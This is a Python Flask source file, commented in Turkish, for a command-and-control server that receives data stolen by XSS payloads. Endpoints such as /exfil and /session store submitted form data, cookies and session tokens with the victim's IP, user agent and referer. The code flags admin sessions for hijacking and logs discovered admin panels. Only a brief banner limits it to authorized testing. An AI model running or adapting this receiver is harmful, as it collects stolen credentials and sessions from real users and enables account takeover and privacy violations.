# Örnek C2 Server - Exfiltration Data Receiver

from flask import Flask, request, jsonify
import json
from datetime import datetime
from pathlib import Path

app = Flask(__name__)

# Exfiltrated data'yı kaydetmek için dizin
EXFIL_DIR = Path("exfiltrated_data")
EXFIL_DIR.mkdir(exist_ok=True)

@app.route('/exfil', methods=['POST', 'GET'])
def receive_exfiltration():
    """XSS payload'larından gelen veriyi al"""
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S_%f")
    
    try:
        # POST verisi
        if request.method == 'POST':
            if request.is_json:
                data = request.json
            else:
                data = {
                    "form_data": request.form.to_dict(),
                    "raw": request.data.decode('utf-8', errors='ignore')
                }
        # GET verisi (query string)
        else:
            data = request.args.to_dict()
        
        # Metadata ekle
        exfil_data = {
            "timestamp": timestamp,
            "source_ip": request.remote_addr,
            "user_agent": request.headers.get('User-Agent'),
            "referer": request.headers.get('Referer'),
            "data": data
        }
        
        # Dosyaya kaydet
        output_file = EXFIL_DIR / f"exfil_{timestamp}.json"
        with open(output_file, 'w') as f:
            json.dump(exfil_data, f, indent=2)
        
        print(f"[+] Exfiltration alındı: {output_file}")
        print(f"    Source: {request.remote_addr}")
        print(f"    Data: {json.dumps(data, indent=2)}")
        
        return jsonify({"status": "success"}), 200
        
    except Exception as e:
        print(f"[-] Hata: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/session', methods=['POST'])
def receive_session():
    """Session hijacking verilerini al"""
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S_%f")
    
    data = request.json
    
    output_file = EXFIL_DIR / f"session_{timestamp}.json"
    with open(output_file, 'w') as f:
        json.dump({
            "timestamp": timestamp,
            "source_ip": request.remote_addr,
            "data": data
        }, f, indent=2)
    
    print(f"[+] SESSION DATA alındı: {output_file}")
    
    # Admin session mı kontrol et
    cookies = data.get('cookies', '')
    if any(pattern in cookies.lower() for pattern in ['admin', 'root', 'superuser']):
        print("    [!] ⚠️  ADMIN SESSION TESPİT EDİLDİ!")
    
    return jsonify({"status": "success"}), 200

@app.route('/admin_found', methods=['POST'])
def admin_panel_found():
    """Admin panel bulundu bildirimi"""
    data = request.json
    print(f"[+] Admin panel bulundu: {data.get('url')}")
    return jsonify({"status": "success"}), 200

@app.route('/status')
def status():
    """C2 server status"""
    return jsonify({
        "status": "online",
        "exfiltrated_count": len(list(EXFIL_DIR.glob("*.json")))
    })

if __name__ == '__main__':
    print("""
    ╔═══════════════════════════════════════════╗
    ║     C2 Server - Exfiltration Receiver     ║
    ║                                           ║
    ║  Endpoints:                               ║
    ║  - POST /exfil      : Data exfiltration   ║
    ║  - POST /session    : Session data        ║
    ║  - POST /admin_found: Admin panel alert   ║
    ║  - GET  /status     : Server status       ║
    ╚═══════════════════════════════════════════╝
    
    ⚠️  UYARI: Sadece yetkili test ortamlarında kullanın!
    """)
    
    # HTTPS yerine HTTP kullanıyoruz (test amaçlı)
    # Production'da SSL sertifikası ile HTTPS kullanın
    app.run(host='0.0.0.0', port=8080, debug=True)
